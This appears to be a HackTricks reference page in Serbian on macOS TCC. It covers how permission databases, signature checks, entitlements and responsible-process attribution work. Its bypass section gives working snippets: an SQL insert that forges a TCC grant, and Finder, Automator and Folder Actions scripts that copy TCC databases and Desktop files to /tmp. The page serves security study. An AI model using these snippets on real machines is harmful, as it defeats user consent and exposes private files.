# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Osnovne informacije**

**TCC (Transparency, Consent, and Control)** je bezbednosni protokol koji reguliše dozvole aplikacija. Njegova glavna uloga je zaštita osetljivih funkcija kao što su **usluge lokacije, kontakti, fotografije, mikrofon, kamera, funkcije pristupačnosti i potpuni pristup disku**. Zahtevanjem izričitog pristanka korisnika pre nego što aplikaciji odobri pristup ovim funkcijama, TCC unapređuje privatnost i kontrolu korisnika nad sopstvenim podacima.

Korisnici se susreću sa TCC-om kada aplikacije zatraže pristup zaštićenim funkcijama. Tada se prikazuje upit koji korisnicima omogućava da **odobre ili odbiju pristup**. Pored toga, TCC prihvata neposredne radnje korisnika, kao što je **prevlačenje i otpuštanje datoteka u aplikaciju**, kao osnov za odobravanje pristupa određenim datotekama, čime se obezbeđuje da aplikacije imaju pristup samo onome što je izričito dozvoljeno.

![Primer TCC upita](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

Za **TCC** je zadužen **demon** koji se nalazi na putanji `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` i konfigurisan je u `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (gde se registruje Mach servis `com.apple.tccd.system`).

Postoji **tccd u korisničkom režimu** koji radi za svakog prijavljenog korisnika, definisan je u `/System/Library/LaunchAgents/com.apple.tccd.plist` i registruje Mach servise `com.apple.tccd` i `com.apple.usernotifications.delegate.com.apple.tccd`.

Ovde možete videti kako se tccd izvršava i kao sistemski proces i kao korisnički proces:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Dozvole se **nasleđuju od nadređene** aplikacije, a **dozvole** se **prate** na osnovu **Bundle ID-a** i **Developer ID-a**.

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC baze podataka

Odobrenja i odbijanja zatim se čuvaju u nekoliko TCC baza podataka:

- Baza podataka za ceo sistem nalazi se u **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Ova baza podataka je **zaštićena SIP-om**, pa samo zaobilaženje SIP-a omogućava upis u nju.
- Korisnička TCC baza podataka **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** služi za podešavanja pojedinačnih korisnika.
  - Ova baza podataka je zaštićena tako da samo procesi sa visokim TCC privilegijama, kao što je Full Disk Access, mogu da upisuju u nju (ali nije zaštićena SIP-om).

> [!WARNING]
> Prethodne baze podataka su takođe **zaštićene TCC-om od čitanja**. Zato **nećete moći da čitate** TCC bazu podataka svog običnog korisničkog naloga osim iz procesa sa TCC privilegijama.
>
> Ipak, imajte na umu da proces sa tako visokim privilegijama (kao što su **FDA** ili **`kTCCServiceEndpointSecurityClient`**) može da upisuje u korisničku TCC bazu podataka.

- Postoji **treća** TCC baza podataka u **`/var/db/locationd/clients.plist`** koja označava klijente kojima je dozvoljen **pristup uslugama lokacije**.
- U **`/Library/Application Support/com.apple.TCC/REG.db`** beleže se putanje registrovanih TCC baza podataka. Podmetnuta korisnička baza podataka može biti odbijena ako nije registrovana; samo poznavanje ove putanje ne omogućava pristup nijednoj od te dve baze podataka.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** sadrži odluke kojima se upravlja putem Privacy Preferences Policy Control (PPPC). Proverite je kada aplikacija ima odobrenje dodeljeno kroz upravljane postavke koje ne postoji među uobičajenim redovima `access`.<sup>[[7]](#references)</sup>
- Datoteka **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**, zaštićena SIP-om (ali dostupna svima za čitanje), predstavlja listu dozvoljenih aplikacija kojima je potreban TCC izuzetak.

> [!TIP]
> TCC baza podataka u **iOS-u** nalazi se u **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> **Korisnički interfejs centra za obaveštenja** može da **menja sistemsku TCC bazu podataka**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Međutim, korisnici mogu da **resetuju pravila** pomoću uslužnog programa komandne linije **`tccutil`**; za taj program nije dokumentovana operacija upita.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Postavljanje upita bazama podataka

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Proverom obe baze podataka možete utvrditi koje je dozvole aplikacija dobila, koje su joj uskraćene, a koje nema (za njih će zatražiti odobrenje).

- **`service`** je tekstualni prikaz TCC **dozvole**
- **`client`** je **bundle ID** ili **putanja do binarne datoteke** kojoj pripadaju dozvole
- **`client_type`** označava da li je u pitanju Bundle Identifier (0) ili apsolutna putanja (1)

<details>

<summary>Kako izvršiti ako je u pitanju apsolutna putanja</summary>

Samo izvršite **`launctl load you_bin.plist`**, uz plist poput ovog:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** може имати различите вредности: denied(0), unknown(1), allowed(2) или limited(3).
- **`auth_reason`** може имати следеће вредности: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Поље **csreq** служи да одреди како се проверава бинарна датотека пре извршавања и доделе TCC дозвола:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Za više informacija o **ostalim poljima** tabele [**pogledajte ovaj blog post**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Možete proveriti i **već dodeljene dozvole** aplikacijama u `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Korisnici mogu da **resetuju** pravila pomoću **`tccutil`**, ali moraju da pregledaju baze podataka da bi proverili dodeljene dozvole.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Resetovanje TCC dozvola

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Identifikujte odobrenja za pošiljaoca i cilj Apple Events događaja

Odobrenje za automatizaciju predstavlja odluku **od pošiljaoca ka cilju**, a ne dozvolu za upravljanje svakom aplikacijom. Ako imate pristup korisničkoj bazi podataka, navedite dozvoljene parove pošiljaoca i cilja pre nego što isprobate [Apple Events](macos-apple-events.md) ili postupke za Finder opisane u nastavku. `csreq` identifikuje pošiljaoca, a `indirect_object_code_identity` identifikuje cilj; dekodirajte svaki blob koji nije null pomoću metode `csreq` opisane iznad.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC provere potpisa

TCC **baza podataka** čuva **Bundle ID** aplikacije, ali takođe **čuva** **informacije** o **potpisu** kako bi se **osiguralo** da je aplikacija koja traži dozvolu zaista ona prava.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Zato druge aplikacije sa istim imenom i bundle ID-jem neće moći da koriste dozvole dodeljene drugim aplikacijama.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Ovlašćenja i TCC dozvole

TCC odobrenje ne ukida ograničenja **App Sandbox-a**. Klijentu kamere koji radi u sandbox-u potrebno je `com.apple.security.device.camera`; Apple ovu mogućnost pruža i aplikacijama koje koriste Hardened Runtime. Nijedno od tih ovlašćenja ne zaobilazi zaseban zahtev za pristanak korisnika. Nemojte smatrati ovlašćenje za sandbox bezuslovnim preduslovom za svaki proces koji ne radi u sandbox-u. Kada zahtev ne uspe, proverite i ovlašćenja izvršne datoteke i aplikaciju odgovornu za zahtev.<sup>[[8]](#references)[[9]](#references)</sup>

Imajte u vidu da su ovlašćenja plist datoteke i deo potpisa koda. U potpisu koda se dodatno heširaju u posebnim slotovima, a mogu ih proveravati kod kernela u kernelu ili kod u korisničkom prostoru pomoću `csops(#169)` ili `csops_audittoken(#170)`.

Međutim, da bi aplikacije **pristupile** **određenim korisničkim fasciklama**, kao što su `~/Desktop`, `~/Downloads` i `~/Documents`, **nisu im potrebna** nikakva posebna **ovlašćenja.** Sistem će transparentno upravljati pristupom i, po potrebi, **zatražiti dozvolu od korisnika**.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple-ove aplikacije **neće prikazivati zahteve za dozvolu**. One imaju **unapred dodeljena prava** na listi svojih **ovlašćenja**, što znači da **nikada neće prikazati iskačući prozor**, **niti** će se pojaviti u bilo kojoj od **TCC baza podataka.** Na primer:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Ovo će sprečiti da Calendar traži od korisnika pristup podsetnicima, kalendaru i adresaru.

> [!TIP]
> Pored dela zvanične dokumentacije o entitlementima, moguće je pronaći i nezvanične **zanimljive informacije o entitlementima na** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Neke TCC dozvole su: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Ne postoji javno dostupan spisak koji ih sve definiše, ali možete pogledati ovaj [**spisak poznatih dozvola**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Osetljive nezaštićene lokacije

- $HOME (sam po sebi)
- $HOME/.ssh, $HOME/.aws itd.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Namera korisnika / com.apple.macl

Kao što je ranije pomenuto, moguće je **dodeliti aplikaciji pristup datoteci tako što ćete je prevući\&pustiti na aplikaciju**. Taj pristup neće biti zabeležen ni u jednoj TCC bazi podataka, već kao **prošireni** **atribut datoteke**. Taj atribut će **čuvati UUID** aplikacije kojoj je pristup dozvoljen:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Zanimljivo je da atribut **`com.apple.macl`** kontroliše **Sandbox**, a ne tccd.
>
> Imajte u vidu i sledeće: ako datoteku koja omogućava pristup na osnovu UUID-a neke aplikacije na vašem računaru prenesete na drugi računar, ona tamo neće omogućiti pristup toj aplikaciji, jer će ista aplikacija imati drugačije UID-ove.

Prošireni atribut `com.apple.macl` **ne može da se ukloni** kao drugi prošireni atributi jer je **zaštićen SIP-om**. Međutim, kao što je [**objašnjeno u ovom tekstu**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), moguće ga je onemogućiti tako što ćete datoteku **zapakovati u ZIP arhivu**, **obrisati** je, a zatim je **raspakovati**.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU mehanizam odgovornog procesa

U macOS/iOS-u, mehanizam **odgovornog procesa** ključna je bezbednosna funkcija koju koriste okvir **TCC (Transparency, Consent, and Control)** i drugi bezbednosni sistemi da prate koji je proces na kraju odgovoran za neku radnju, čak i kada ona prolazi kroz niz podređenih procesa.

Kada TCC proverava dozvole (npr. za kameru, mikrofon ili lokaciju), ne proverava uvek neposredni proces koji upućuje zahtev. Umesto toga, proverava **odgovorni proces** — obično GUI aplikaciju koja je pokrenula radnju, čak i ako stvarni zahtev dolazi od pomoćnog procesa ili demona.

Da biste utvrdili kojoj se aplikaciji zahtev zaista pripisuje, pratite TCC-ove poruke `AttributionChain` dok pokrećete zaštićenu operaciju. To je pouzdanije nego da dodelite dozvolu pomoćnom izvršnom fajlu samo zato što je on pozvao API. Uporedite prijavljeni identitet sa bundle ID-jem ili putanjom i zahtevom za potpisivanje u odgovarajućem redu `access`.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Kako se postavlja odgovorni proces</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Polja strukture procesa

Svaki proces u XNU održava dva ključna UUID identifikatora:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: Sopstveni UUID procesa (iz naredbe za učitavanje `LC_UUID` njegove Mach-O binarne datoteke)
- **`p_responsible_pid`**: PID odgovornog procesa
- **`p_responsible_uuid`**: UUID odgovornog procesa (ostaje sačuvan čak i nakon što se taj proces završi)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Kako se određuje odgovorni proces

1. **Tokom kreiranja procesa (Fork)**

Kada se novi proces kreira pomoću `fork()` ili `posix_spawn()`, odgovorni proces se nasleđuje od roditeljskog procesa (sistemski poziv `exec()` ponovo koristi postojeću strukturu `proc`, pa se ovaj korak tu ne ponavlja):

**Lokacija**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Ključne tačke:**
- Podređeni procesi **nasleđuju** `p_responsible_pid` nadređenog procesa
- Time se kroz hijerarhiju procesa stvara **lanac odgovornosti**
- Odgovorni proces obično ukazuje na izvornu GUI aplikaciju

2. **Osnovna funkcija: `proc_set_responsible_pid()`**

**Lokacija**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Šta ova funkcija radi:**
1. **Postavlja PID odgovornog procesa** u ciljnom procesu
2. **Pronalazi odgovorni proces** pomoću `proc_find()` (povećava broj referenci)
3. **Kopira UUID** iz `p_uuid` odgovornog procesa u `p_responsible_uuid` ciljnog procesa
4. **Oslobađa referencu** pomoću `proc_rele()` (smanjuje broj referenci)

3. **Zašto čuvati i PID i UUID?**

Pristup sa čuvanjem obe vrednosti rešava kritičan problem:

| Polje | Svrha | Problem | Rešenje |
|-------|---------|---------|----------|
| `p_responsible_pid` | Brzo pronalaženje trenutno aktivnog procesa | PID se može ponovo koristiti nakon završetka procesa | Koristi se za pronalaženje aktivnog procesa |
| `p_responsible_uuid` | Trajna identifikacija | Ostaje dostupan nakon završetka procesa | Koristi se za bezbednosne provere i reviziju |

**Problem**: Ako se odgovorni proces završi pre podređenog procesa, njegov PID može biti ponovo dodeljen potpuno drugom procesu.

**Rešenje**: UUID je nepromenljiv i jedinstveno identifikuje konkretnu binarnu datoteku koja je bila odgovorna, čak i nakon završetka njenog procesa.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Tok kreiranja procesa

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Izvor UUID-a: komanda učitavanja LC_UUID

UUID sačuvan u `p_uuid` potiče iz **komande učitavanja `LC_UUID` izvršne datoteke Mach-O**:

1. **Vreme kompajliranja**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Vreme izvršavanja**

**Lokacija**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Čuva se u strukturi procesa**

**Lokacija**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Lokacija**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC eskalacija privilegija i zaobilaženja

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Dodavanje unosa u TCC

Ako u nekom trenutku uspete da dobijete pristup za pisanje u TCC bazu podataka, možete upotrebiti nešto poput sledećeg da dodate unos (uklonite komentare):

<details>

<summary>Primer dodavanja unosa u TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCC payloadi

Ako ste uspeli da pristupite aplikaciji sa određenim TCC dozvolama, pogledajte sledeću stranicu sa TCC payloadima da biste ih iskoristili:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Saznajte više o Apple Events ovde:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automatizacija (Finder) do FDA\*

Naziv dozvole za automatizaciju u TCC-u je: **`kTCCServiceAppleEvents`**\
Ova konkretna TCC dozvola u TCC bazi podataka takođe određuje **aplikaciju kojom se može upravljati** (dakle, dozvola ne omogućava upravljanje baš svime).

**Finder** je aplikacija koja **uvek ima FDA** (čak i ako se to ne prikazuje u korisničkom interfejsu), pa ako nad njim imate privilegije za **automatizaciju**, možete da iskoristite njegove privilegije da ga **navedete da obavi određene radnje**.\
U ovom slučaju, vašoj aplikaciji bila bi potrebna dozvola **`kTCCServiceAppleEvents`** nad **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Jedna prijavljena varijanta upisa, kada je dostupna putanja za automatizaciju Findera, jeste da Finder **preimenuje korisnički direktorijum `com.apple.TCC`**. Baza podataka na preimenovanoj putanji zatim je kopirana u privremeni direktorijum, tamo izmenjena, vraćena kopiranjem, a direktorijumu je vraćeno prvobitno ime. Novi red `kTCCServiceAppleEvents` mora da identifikuje **oba identiteta** — binarnu datoteku koja šalje zahtev i Finder — uključujući njihove zahteve u pogledu koda; dodeljivanje dozvole pošiljaocu bez identiteta cilja nije isto. Ova tehnika zavisi od putanje, pa je proverite na ciljnoj verziji macOS-a umesto da pretpostavite da sama automatizacija Findera omogućava proizvoljan upis u bazu podataka.<sup>[[11]](#references)</sup>

> [!WARNING]
> Sa ovom dozvolom moći ćete da **zatražite od Findera da pristupi fasciklama ograničenim TCC-om** i preda vam datoteke, ali, koliko mi je poznato, **nećete moći da naterate Finder da izvrši proizvoljan kod** kako biste u potpunosti zloupotrebili njegov FDA pristup.
>
> Zato nećete moći da iskoristite sve mogućnosti koje pruža FDA.

Ovo je TCC zahtev za dobijanje privilegija za automatizaciju Findera:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Imajte u vidu da aplikacija **Automator** ima TCC dozvolu **`kTCCServiceAppleEvents`** i zato može da **kontroliše bilo koju aplikaciju**, poput Findera. Ako imate dozvolu da kontrolišete Automator, mogli biste da kontrolišete i **Finder** pomoću koda kao što je ovaj ispod:

<details>

<summary>Dobijanje shell pristupa unutar aplikacije Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Isto važi za **aplikaciju Script Editor**, koja može da kontroliše Finder, ali se pomoću AppleScript-a ne može primorati da izvrši skriptu.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Automatizacija (SE) za neke TCC dozvole

**System Events može da kreira Folder Actions, a Folder Actions mogu da pristupaju nekim TCC fasciklama** (Desktop, Documents & Downloads), pa se skripta poput sledeće može koristiti za zloupotrebu ovog ponašanja:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automatizacija (SE) + Pristupačnost za FDA

